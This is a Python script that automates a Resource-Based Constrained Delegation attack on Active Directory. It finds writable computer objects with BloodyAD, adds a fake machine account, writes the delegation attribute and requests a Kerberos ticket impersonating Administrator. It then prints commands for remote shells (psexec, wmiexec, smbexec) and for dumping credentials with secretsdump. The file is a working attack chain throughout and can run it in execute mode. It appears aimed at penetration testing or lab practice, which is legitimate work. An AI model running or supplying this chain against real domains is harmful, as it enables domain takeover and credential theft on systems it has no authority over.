#!/usr/bin/env python3
"""
RBCD Attack Chain - Auto-Discovery, Command Generator & Runner
Version: 0.9

Uses BloodyAD to discover computers where the authenticated user has
dangerous ACL rights (GenericAll, GenericWrite, WriteDacl, WriteOwner),
then generates/executes the full Resource-Based Constrained Delegation
attack chain using Impacket tools and NetExec.

Usage:
    # Auto-discover targets (minimal input):
    python3 rbcd_attack.py --dc-ip <DC_IP> --domain <DOMAIN> \
        -u <USER> -p '<PASSWORD>'

    # Specify target explicitly:
    python3 rbcd_attack.py --dc-ip <DC_IP> --domain <DOMAIN> \
        -u <USER> -p '<PASSWORD>' --target-computer '<TARGET$>'

    # Execute mode:
    python3 rbcd_attack.py --dc-ip <DC_IP> --domain <DOMAIN> \
        -u <USER> -p '<PASSWORD>' --execute
"""

import argparse
import json
import subprocess
import shutil
import sys
import os
import re

__version__ = "0.9"


# ===== ANSI colors ==========================================================

class C:
    """ANSI color codes — disabled when stdout is not a terminal."""
    _enabled = sys.stdout.isatty()

    RESET   = "\033[0m"   if _enabled else ""
    BOLD    = "\033[1m"   if _enabled else ""
    DIM     = "\033[2m"   if _enabled else ""

    RED     = "\033[91m"  if _enabled else ""
    GREEN   = "\033[92m"  if _enabled else ""
    YELLOW  = "\033[93m"  if _enabled else ""
    BLUE    = "\033[94m"  if _enabled else ""
    MAGENTA = "\033[95m"  if _enabled else ""
    CYAN    = "\033[96m"  if _enabled else ""
    WHITE   = "\033[97m"  if _enabled else ""

    # Semantic aliases
    OK      = GREEN
    WARN    = YELLOW
    FAIL    = RED
    INFO    = CYAN
    CMD     = YELLOW
    STEP    = MAGENTA
    HEADER  = BOLD + CYAN
    TARGET  = BOLD + GREEN
    NOTE    = DIM


# ===== helpers =============================================================

def check_tool(name: str) -> str | None:
    """Return the full path of a tool if it exists on PATH."""
    return shutil.which(name)


def run_command(cmd: str) -> tuple[str, str, int]:
    """Run a shell command and return (stdout, stderr, returncode)."""
    result = subprocess.run(cmd, shell=True, text=True, capture_output=True)
    return result.stdout, result.stderr, result.returncode


def print_command_output(stdout: str, stderr: str, returncode: int) -> None:
    """Print command output with indentation."""
    if stdout:
        for line in stdout.strip().splitlines():
            print(f"      {line}")
    if stderr:
        for line in stderr.strip().splitlines():
            print(f"      {C.DIM}{line}{C.RESET}")
    if returncode != 0:
        print(f"  {C.FAIL}[!] Command exited with code {returncode}{C.RESET}")


def step_pause(step_num: int, total: int) -> None:
    """Pause between steps, quit if requested."""
    if step_num < total:
        resp = input(f"\n  {C.DIM}Press Enter to continue, or 'q' to quit: {C.RESET}")
        if resp.strip().lower() == "q":
            print(f"  {C.INFO}[*] Stopped.{C.RESET}")
            sys.exit(0)


# ===== BloodyAD-based target discovery =====================================

def find_bloodyad() -> str | None:
    """
    Locate the bloodyad command. Checks:
      1. 'bloodyad' on PATH (pip-installed)
      2. 'locate' to find bloodyAD.py on disk
    Returns the command string to use, or None.
    """
    if check_tool("bloodyad"):
        return "bloodyad"
    # Fall back to locate
    try:
        result = subprocess.run(
            ["locate", "-i", "-l", "1", "bloodyAD.py"],
            text=True, capture_output=True, timeout=5,
        )
        if result.returncode == 0 and result.stdout.strip():
            path = result.stdout.strip().splitlines()[0]
            if os.path.isfile(path):
                print(f"  {C.OK}[*] Found BloodyAD via locate: {path}{C.RESET}")
                return f"python3 {path}"
    except (FileNotFoundError, subprocess.TimeoutExpired):
        pass
    return None


def install_bloodyad(install_dir: str = "/opt/bloodyAD") -> str | None:
    """
    Clone BloodyAD from GitHub and return the command to run it.
    Falls back to pip install if git clone fails.
    """
    print(f"  {C.INFO}[*] Downloading BloodyAD...{C.RESET}")

    # Try git clone first
    if check_tool("git"):
        clone_cmd = f"git clone https://github.com/CravateRouge/bloodyAD {install_dir}"
        print(f"  {C.CMD}[>] {clone_cmd}{C.RESET}")
        stdout, stderr, rc = run_command(clone_cmd)
        if rc == 0:
            script = os.path.join(install_dir, "bloodyAD.py")
            if os.path.isfile(script):
                print(f"  {C.OK}[+] BloodyAD installed to {install_dir}{C.RESET}")
                return f"python3 {script}"
            # Some versions use a different entry point
            script_alt = os.path.join(install_dir, "bloodyAD", "main.py")
            if os.path.isfile(script_alt):
                print(f"  {C.OK}[+] BloodyAD installed to {install_dir}{C.RESET}")
                return f"python3 {script_alt}"
            print(f"  {C.WARN}[!] Clone succeeded but can't find bloodyAD.py{C.RESET}")
        else:
            if stderr:
                for line in stderr.strip().splitlines():
                    print(f"      {C.DIM}{line}{C.RESET}")

    # Fall back to pip
    print(f"  {C.INFO}[*] Trying pip install...{C.RESET}")
    pip_cmd = "pip install bloodyAD --break-system-packages"
    print(f"  {C.CMD}[>] {pip_cmd}{C.RESET}")
    stdout, stderr, rc = run_command(pip_cmd)
    if rc == 0 and check_tool("bloodyad"):
        print(f"  {C.OK}[+] BloodyAD installed via pip{C.RESET}")
        return "bloodyad"

    if stderr:
        for line in stderr.strip().splitlines()[-3:]:
            print(f"      {C.DIM}{line}{C.RESET}")

    return None


def discover_targets(dc_ip: str, domain: str, username: str,
                     password: str, bloodyad_cmd: str = "bloodyad") -> list[dict]:
    """
    Use BloodyAD to find computer objects where the authenticated user
    has WRITE permissions (GenericAll, GenericWrite, WriteDacl, WriteOwner).

    Runs:
        bloodyad --host <DC> -d <domain> -u <user> -p <pass> \
            get writable --otype COMPUTER --right WRITE --detail --json

    Returns a list of dicts:
        [{"name": "COMPUTER$", "dn": "CN=...", "rights": "WRITE"}]
    """
    # Build base args (--json is a global flag, must go before subcommand)
    base_args = (
        f"{bloodyad_cmd} --host {dc_ip} -d {domain} "
        f"-u '{username}' -p '{password}'"
    )
    subcmd = "get writable --otype COMPUTER --right WRITE --detail"

    # Try with --json first (global flag before 'get')
    cmd = f"{base_args} --json {subcmd}"
    print(f"  {C.CMD}[>] {cmd}{C.RESET}\n")
    stdout, stderr, rc = run_command(cmd)

    if rc != 0:
        # Fall back without --json
        print(f"  {C.INFO}[*] --json not supported, retrying plain text...{C.RESET}")
        cmd = f"{base_args} {subcmd}"
        print(f"  {C.CMD}[>] {cmd}{C.RESET}\n")
        stdout, stderr, rc = run_command(cmd)

        if rc != 0:
            print(f"  {C.FAIL}[!] BloodyAD failed (exit code {rc}).{C.RESET}")
            if stderr:
                for line in stderr.strip().splitlines():
                    print(f"      {C.DIM}{line}{C.RESET}")
            return []

        # Show raw output for debugging
        if stdout.strip():
            print(f"  {C.DIM}[*] Raw BloodyAD output:")
            for line in stdout.strip().splitlines():
                print(f"      {line}")
            print(C.RESET)
        else:
            print(f"  {C.WARN}[*] BloodyAD returned no output.{C.RESET}")

        return _parse_bloodyad_text(stdout)

    # JSON mode succeeded — show raw output for debugging
    if stdout.strip():
        print(f"  {C.DIM}[*] Raw BloodyAD output:")
        for line in stdout.strip().splitlines()[:20]:
            print(f"      {line}")
        if len(stdout.strip().splitlines()) > 20:
            print(f"      ... ({len(stdout.strip().splitlines())} lines total)")
        print(C.RESET)
    else:
        print(f"  {C.WARN}[*] BloodyAD returned no output.{C.RESET}")

    return _parse_bloodyad_json(stdout)


def _parse_bloodyad_json(output: str) -> list[dict]:
    """Parse BloodyAD --json output for writable computer objects."""
    targets = []
    # BloodyAD --json may output one JSON object per line, or a JSON array
    try:
        data = json.loads(output)
        if isinstance(data, list):
            entries = data
        else:
            entries = [data]
    except json.JSONDecodeError:
        # Try line-by-line JSON (NDJSON)
        entries = []
        for line in output.strip().splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                entries.append(json.loads(line))
            except json.JSONDecodeError:
                continue

    def _unlist(val):
        """If val is a list, return first element as str; else str(val)."""
        if isinstance(val, list):
            return str(val[0]) if val else ""
        return str(val) if val else ""

    for entry in entries:
        dn = _unlist(entry.get("distinguishedName", entry.get("dn", "")))

        # With --detail, attribute values are permissions like ["WRITE"],
        # NOT actual values. So always extract the name from the DN.
        name = ""
        if dn and not dn.upper().startswith("WRITE"):
            m = re.match(r"CN=([^,]+)", dn, re.IGNORECASE)
            if m:
                name = m.group(1)
                if not name.endswith("$"):
                    name += "$"

        # Count writable attributes (skip the DN key itself)
        writable_attrs = []
        for key, val in entry.items():
            if key.lower() in ("distinguishedname", "dn"):
                continue
            if isinstance(val, list) and any(str(v) == "WRITE" for v in val):
                writable_attrs.append(key)
            elif isinstance(val, str) and val == "WRITE":
                writable_attrs.append(key)

        if writable_attrs:
            rights = f"WRITE ({len(writable_attrs)} attrs)"
        else:
            rights = "WRITE"

        if not name:
            continue

        # Skip deleted AD objects (Recycle Bin tombstones)
        if "\\0ADEL:" in name or "\0ADEL:" in name or "DEL:" in dn.upper():
            continue

        # Tag Domain Controllers so user can see them
        if "Domain Controllers" in dn:
            rights += " [DC]"

        targets.append({"name": str(name), "dn": str(dn), "rights": str(rights)})

    return targets


def _parse_bloodyad_text(output: str) -> list[dict]:
    """
    Parse BloodyAD plain-text output. Handles multiple formats:
        Format A (key: value pairs):
            distinguishedName: CN=COMPUTER,CN=Computers,DC=domain,DC=local
            permission: WRITE

        Format B (just DNs, one per line):
            CN=COMPUTER,CN=Computers,DC=domain,DC=local

    Also catches computer names mentioned as 'CN=NAME' anywhere.
    """
    targets = []
    current_dn = ""
    current_rights = ""
    seen_dns = set()

    for line in output.splitlines():
        line = line.strip()
        if not line:
            # Blank line may separate entries — flush current
            if current_dn and current_dn not in seen_dns:
                m = re.match(r"CN=([^,]+)", current_dn, re.IGNORECASE)
                name = m.group(1) if m else current_dn
                if not name.endswith("$"):
                    name += "$"
                targets.append({
                    "name": name,
                    "dn": current_dn,
                    "rights": current_rights or "WRITE",
                })
                seen_dns.add(current_dn)
            current_dn = ""
            current_rights = ""
            continue

        if line.lower().startswith("distinguishedname:"):
            current_dn = line.split(":", 1)[1].strip()
        elif line.lower().startswith("permission:") or line.lower().startswith("right:"):
            current_rights = line.split(":", 1)[1].strip()
        elif line.upper().startswith("CN=") and ",DC=" in line.upper():
            # Bare DN line (format B)
            current_dn = line

    # Flush last entry
    if current_dn and current_dn not in seen_dns:
        m = re.match(r"CN=([^,]+)", current_dn, re.IGNORECASE)
        name = m.group(1) if m else current_dn
        if not name.endswith("$"):
            name += "$"
        targets.append({
            "name": name,
            "dn": current_dn,
            "rights": current_rights or "WRITE",
        })

    return targets


def select_target(targets: list[dict]) -> dict | None:
    """Present discovered targets and let the user pick one."""
    if not targets:
        return None

    if len(targets) == 1:
        t = targets[0]
        print(f"\n  {C.OK}[*] Single target found: {C.TARGET}{t['name']}{C.RESET}  ({t['rights']})")
        return t

    print(f"\n  {'=' * 60}")
    print(f"  {C.OK}Discovered {C.BOLD}{len(targets)}{C.RESET}{C.OK} RBCD-eligible target(s):{C.RESET}\n")
    for idx, t in enumerate(targets, 1):
        rights = t['rights'] if isinstance(t['rights'], str) else str(t['rights'])
        dc_tag = f" {C.WARN}[DC]{C.RESET}" if "[DC]" in rights else ""
        rights_clean = rights.replace(" [DC]", "")
        print(f"    {C.BOLD}[{idx}]{C.RESET} {C.TARGET}{t['name']:<25}{C.RESET} {C.DIM}{rights_clean}{C.RESET}{dc_tag}")
    print()

    while True:
        choice = input(f"  {C.CYAN}Select target [1-{len(targets)}] (or 'q' to quit): {C.RESET}").strip()
        if choice.lower() == "q":
            sys.exit(0)
        try:
            idx = int(choice)
            if 1 <= idx <= len(targets):
                return targets[idx - 1]
        except ValueError:
            pass
        print(f"  {C.FAIL}[!] Enter a number between 1 and {len(targets)}.{C.RESET}")


# ===== RBCD detection from recon output ====================================

def check_existing_rbcd(output: str, target_computer: str) -> str | None:
    """
    Parse --find-delegation output for an existing RBCD entry on the target.
    Returns the delegate-from account name if found, None otherwise.

    Example line:
        YOURPC$  Computer  Resource-Based Constrained  HYDRA-DC$
    """
    target_clean = target_computer.rstrip("$").upper()
    for line in output.splitlines():
        if "Resource-Based Constrained" in line:
            match = re.search(
                r"(\S+\$)\s+\S+\s+Resource-Based Constrained\s+(\S+)",
                line,
            )
            if match and match.group(2).rstrip("$").upper() == target_clean:
                return match.group(1)
    return None


# ===== attack chain ========================================================

def run_recon(args) -> str | None:
    """
    Step 1: Run delegation recon and check for existing RBCD on the target.
    Returns the delegate-from account if RBCD already exists, None otherwise.
    """
    print(f"\n{C.HEADER}{'=' * 70}")
    print(f"  Step 1: Enumerate existing delegation")
    print(f"{'=' * 70}{C.RESET}")
    print(f"  {C.NOTE}Note: Checking for existing RBCD on the target.{C.RESET}\n")

    find_cmd = (
        f"nxc ldap {args.dc_ip} -u '{args.username}' -p '{args.password}' "
        f"--find-delegation"
    )
    trusted_cmd = (
        f"nxc ldap {args.dc_ip} -u '{args.username}' -p '{args.password}' "
        f"--trusted-for-delegation"
    )

    print(f"  {C.CMD}[>] {find_cmd}{C.RESET}")
    stdout, stderr, rc = run_command(find_cmd)
    combined_output = stdout + stderr
    print_command_output(stdout, stderr, rc)

    print(f"\n  {C.CMD}[>] {trusted_cmd}{C.RESET}")
    stdout2, stderr2, rc2 = run_command(trusted_cmd)
    print_command_output(stdout2, stderr2, rc2)

    existing = check_existing_rbcd(combined_output, args.target_computer)
    if existing:
        print(f"\n  {C.WARN}[*] RBCD already configured: {existing} -> {args.target_computer}{C.RESET}")
        print(f"  {C.INFO}[*] Skipping steps 2 & 3 (machine account creation and RBCD write).{C.RESET}")
        return existing
    else:
        print(f"\n  {C.INFO}[*] No existing RBCD found on {args.target_computer}.{C.RESET}")
        print(f"  {C.OK}[*] Will create machine account and configure RBCD.{C.RESET}")
        return None


def run_or_print_step(step_num: int, name: str, commands: list[str],
                      note: str, execute: bool, print_only: bool = False) -> None:
    """Run or print a single step."""
    print(f"\n{C.HEADER}{'=' * 70}")
    print(f"  Step {step_num}: {name}")
    print(f"{'=' * 70}{C.RESET}")
    if note:
        print(f"  {C.NOTE}Note: {note}{C.RESET}\n")

    if print_only or not execute:
        if execute:
            print(f"  {C.DIM}Commands for manual use:{C.RESET}\n")
        for cmd in commands:
            print(f"    {C.CMD}{cmd}{C.RESET}")
        print()
        return

    for cmd in commands:
        if cmd.startswith("export "):
            key, _, value = cmd.partition("=")
            key = key.replace("export ", "").strip()
            value = value.strip().strip("'\"")
            os.environ[key] = value
            print(f"  {C.OK}[*] Set {key}={value}{C.RESET}")
            continue

        print(f"  {C.CMD}[>] {cmd}{C.RESET}")
        try:
            stdout, stderr, rc = run_command(cmd)
            print_command_output(stdout, stderr, rc)
        except Exception as e:
            print(f"  {C.FAIL}[!] Error: {e}{C.RESET}")


def build_and_run(args) -> None:
    """Build the attack chain and run/print it with RBCD detection."""

    domain_user = f"{args.domain}/{args.username}:{args.password}"
    target = args.target_computer
    fake = args.fake_computer

    # Derive the target FQDN for Kerberos
    target_fqdn = f"{target.rstrip('$')}.{args.domain}"
    ccache_file = f"{args.impersonate}@cifs_{target_fqdn}@{args.domain.upper()}.ccache"

    total_steps = 6

    if args.execute:
        print(f"{C.OK}[*] EXECUTE mode - commands will be run interactively.{C.RESET}")

        # Step 1 - Recon with RBCD check
        existing_account = run_recon(args)
        step_pause(1, total_steps)

        if existing_account:
            fake = existing_account
            fake_domain_user = f"{args.domain}/{fake}:{args.fake_password}"

            print(f"\n{C.HEADER}{'=' * 70}")
            print(f"  Step 2 & 3: SKIPPED")
            print(f"{'=' * 70}{C.RESET}")
            print(f"  {C.WARN}RBCD already configured: {fake} can delegate to {target}{C.RESET}")
            print(f"  {C.INFO}Using existing account. Make sure you have its credentials.{C.RESET}\n")
            step_pause(3, total_steps)
        else:
            # Step 2 - Create machine account
            fake_domain_user = f"{args.domain}/{fake}:{args.fake_password}"
            add_cmd = (
                f"impacket-addcomputer -computer-name '{fake}' "
                f"-computer-pass '{args.fake_password}' "
                f"-dc-ip {args.dc_ip} -method LDAPS '{domain_user}'"
            )
            run_or_print_step(
                2, "Create a machine account", [add_cmd],
                "Requires ms-DS-MachineAccountQuota > 0 (default is 10). "
                "Using -method LDAPS ensures the account gets SPNs, which S4U needs.",
                execute=True,
            )
            step_pause(2, total_steps)

            # Step 3 - Write RBCD
            rbcd_cmd = (
                f"impacket-rbcd -delegate-to '{target}' -delegate-from '{fake}' "
                f"-dc-ip {args.dc_ip} -action write '{domain_user}'"
            )
            run_or_print_step(
                3, "Write msDS-AllowedToActOnBehalfOfOtherIdentity on target",
                [rbcd_cmd],
                f"Requires GenericWrite, GenericAll, WriteDacl, or Owns over {target}.",
                execute=True,
            )
            step_pause(3, total_steps)

        # Step 4 - getST
        fake_domain_user = f"{args.domain}/{fake}:{args.fake_password}"
        getst_cmd = (
            f"sudo impacket-getST -spn cifs/{target_fqdn} "
            f"-impersonate {args.impersonate} "
            f"-dc-ip {args.dc_ip} '{fake_domain_user}'"
        )
        run_or_print_step(
            4, "Request service ticket via S4U2Self + S4U2Proxy",
            [getst_cmd],
            f"Saves ticket as {ccache_file}. "
            "Uses sudo to avoid permission denied when writing the .ccache file.",
            execute=True,
        )
        step_pause(4, total_steps)

        # Step 5 - Post-exploitation (print only)
        run_or_print_step(
            5, "Use the ticket (run manually)",
            [
                f"export KRB5CCNAME='{ccache_file}'",
                f"sudo impacket-psexec -k -no-pass {target_fqdn}",
                f"sudo impacket-wmiexec -k -no-pass {target_fqdn}",
                f"sudo impacket-smbexec -k -no-pass {target_fqdn}",
                f"sudo impacket-secretsdump -k -no-pass {target_fqdn}",
            ],
            f"Make sure {target_fqdn} resolves to {args.dc_ip}. "
            f"If not: echo '{args.dc_ip} {target_fqdn}' | sudo tee -a /etc/hosts\n"
            "  These commands are printed for reference — pick the one you need and run it manually.",
            execute=True, print_only=True,
        )
        step_pause(5, total_steps)

        # Step 6 - Cleanup (print only)
        run_or_print_step(
            6, "Cleanup (run manually)",
            [
                (
                    f"impacket-rbcd -delegate-to '{target}' -delegate-from '{fake}' "
                    f"-dc-ip {args.dc_ip} -action flush '{domain_user}'"
                ),
                (
                    f"impacket-addcomputer -computer-name '{fake}' "
                    f"-dc-ip {args.dc_ip} -delete '{domain_user}'"
                ),
            ],
            "Flush the RBCD attribute and remove the machine account. "
            "Deletion requires admin privileges.",
            execute=True, print_only=True,
        )

    else:
        # PRINT mode - show all steps
        fake_domain_user = f"{args.domain}/{fake}:{args.fake_password}"

        print(f"{C.INFO}[*] PRINT mode - showing commands only. Use --execute to run them.{C.RESET}")
        print(f"{C.HEADER}{'=' * 70}")
        print(f"  RBCD Attack Chain")
        print(f"{'=' * 70}{C.RESET}")

        steps = [
            {
                "name": "Enumerate existing delegation",
                "commands": [
                    f"nxc ldap {args.dc_ip} -u '{args.username}' -p '{args.password}' --find-delegation",
                    f"nxc ldap {args.dc_ip} -u '{args.username}' -p '{args.password}' --trusted-for-delegation",
                ],
                "note": "If RBCD is already configured on the target, skip steps 2 & 3.",
            },
            {
                "name": "Create a machine account",
                "commands": [
                    f"impacket-addcomputer -computer-name '{fake}' "
                    f"-computer-pass '{args.fake_password}' "
                    f"-dc-ip {args.dc_ip} -method LDAPS '{domain_user}'",
                ],
                "note": "Requires ms-DS-MachineAccountQuota > 0 (default is 10). "
                        "Using -method LDAPS ensures the account gets SPNs.",
            },
            {
                "name": "Write msDS-AllowedToActOnBehalfOfOtherIdentity on target",
                "commands": [
                    f"impacket-rbcd -delegate-to '{target}' -delegate-from '{fake}' "
                    f"-dc-ip {args.dc_ip} -action write '{domain_user}'",
                ],
                "note": f"Requires GenericWrite, GenericAll, WriteDacl, or Owns over {target}.",
            },
            {
                "name": "Request service ticket via S4U2Self + S4U2Proxy",
                "commands": [
                    f"sudo impacket-getST -spn cifs/{target_fqdn} "
                    f"-impersonate {args.impersonate} "
                    f"-dc-ip {args.dc_ip} '{fake_domain_user}'",
                ],
                "note": f"Saves ticket as {ccache_file}. Uses sudo to write the .ccache file.",
            },
            {
                "name": "Use the ticket (run manually)",
                "commands": [
                    f"export KRB5CCNAME='{ccache_file}'",
                    f"sudo impacket-psexec -k -no-pass {target_fqdn}",
                    f"sudo impacket-wmiexec -k -no-pass {target_fqdn}",
                    f"sudo impacket-smbexec -k -no-pass {target_fqdn}",
                    f"sudo impacket-secretsdump -k -no-pass {target_fqdn}",
                ],
                "note": f"Make sure {target_fqdn} resolves to {args.dc_ip}. "
                        f"If not: echo '{args.dc_ip} {target_fqdn}' | sudo tee -a /etc/hosts",
            },
            {
                "name": "Cleanup (run manually)",
                "commands": [
                    f"impacket-rbcd -delegate-to '{target}' -delegate-from '{fake}' "
                    f"-dc-ip {args.dc_ip} -action flush '{domain_user}'",
                    f"impacket-addcomputer -computer-name '{fake}' "
                    f"-dc-ip {args.dc_ip} -delete '{domain_user}'",
                ],
                "note": "Flush the RBCD attribute and remove the machine account. "
                        "Deletion requires admin privileges.",
            },
        ]

        for i, s in enumerate(steps, 1):
            print(f"\n{C.STEP}--- Step {i}: {s['name']} ---{C.RESET}\n")
            for cmd in s["commands"]:
                print(f"  {C.CMD}{cmd}{C.RESET}\n")
            if s.get("note"):
                print(f"  {C.NOTE}# Note: {s['note']}{C.RESET}")

        print(f"\n{C.HEADER}{'=' * 70}{C.RESET}")


# ===== main ================================================================

def main():
    parser = argparse.ArgumentParser(
        description="RBCD Attack Chain - Auto-Discovery, Command Generator & Runner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )

    parser.add_argument("--dc-ip", required=True, help="Domain controller IP")
    parser.add_argument("--domain", required=True, help="Domain name (e.g. MARVEL.local)")
    parser.add_argument("-u", "--username", required=True, help="Domain username")
    parser.add_argument("-p", "--password", required=True, help="Domain password")
    parser.add_argument(
        "--target-computer", default=None,
        help="Target computer (e.g. HYDRA-DC$). Omit to auto-discover via BloodyAD.",
    )
    parser.add_argument(
        "--fake-computer", default="FAKEPC$",
        help="Name for the machine account to create (default: FAKEPC$)",
    )
    parser.add_argument(
        "--fake-password", default="FakePass123!",
        help="Password for the fake machine account",
    )
    parser.add_argument(
        "--impersonate", default="Administrator",
        help="User to impersonate (default: Administrator)",
    )
    parser.add_argument(
        "--execute", action="store_true",
        help="Actually run the commands (default: print only)",
    )

    parser.add_argument(
        "--version", action="version", version=f"%(prog)s {__version__}",
    )

    args = parser.parse_args()
    print(f"  {C.INFO}[*] rbcd_attack.py v{__version__}{C.RESET}")

    # Sanity checks
    missing = []
    for tool in ["nxc", "impacket-addcomputer", "impacket-rbcd",
                  "impacket-getST", "impacket-psexec"]:
        if not check_tool(tool):
            missing.append(tool)
    if missing:
        print(f"{C.FAIL}[!] Missing tools: {', '.join(missing)}{C.RESET}")
        print(f"    Install impacket and netexec before running.")
        if args.execute:
            sys.exit(1)

    # --- auto-discovery if no target specified ------------------------------
    if args.target_computer is None:
        bloodyad_cmd = find_bloodyad()
        if not bloodyad_cmd:
            print(f"{C.WARN}[!] BloodyAD not found on this system.{C.RESET}")
            resp = input(f"  {C.CYAN}Would you like to download it to /opt/bloodyAD? [Y/n]: {C.RESET}").strip()
            if resp.lower() in ("", "y", "yes"):
                bloodyad_cmd = install_bloodyad()
                if not bloodyad_cmd:
                    print(f"{C.FAIL}[!] Installation failed. Specify --target-computer to skip discovery.{C.RESET}")
                    sys.exit(1)
            else:
                print(f"{C.FAIL}[!] BloodyAD required for auto-discovery. Use --target-computer to skip.{C.RESET}")
                sys.exit(1)

        print(f"{C.HEADER}{'=' * 70}")
        print(f"  RBCD Target Auto-Discovery (BloodyAD ACL Check)")
        print(f"{'=' * 70}{C.RESET}")
        print(f"  {C.INFO}Using: {bloodyad_cmd}{C.RESET}")
        print(f"  {C.INFO}Searching for computer objects writable by '{C.BOLD}{args.username}{C.RESET}{C.INFO}'...{C.RESET}\n")

        targets = discover_targets(
            args.dc_ip, args.domain, args.username, args.password,
            bloodyad_cmd=bloodyad_cmd,
        )

        if not targets:
            print(f"\n  {C.WARN}[!] No writable computer objects found.{C.RESET}")
            print(f"      The user may not have write permissions on any computer object.")
            print(f"      You can still specify --target-computer manually if you know the target.")
            sys.exit(0)

        print(f"\n  {C.OK}[+] Found {C.BOLD}{len(targets)}{C.RESET}{C.OK} writable computer object(s).{C.RESET}")
        chosen = select_target(targets)
        if chosen is None:
            sys.exit(0)

        args.target_computer = chosen["name"]
        print(f"\n  {C.OK}[*] Target selected: {C.TARGET}{args.target_computer}{C.RESET}")
        print(f"      {C.DIM}Rights: {chosen['rights']}{C.RESET}")
        if chosen["dn"]:
            print(f"      {C.DIM}DN: {chosen['dn']}{C.RESET}")
        print()

    build_and_run(args)


if __name__ == "__main__":
    main()
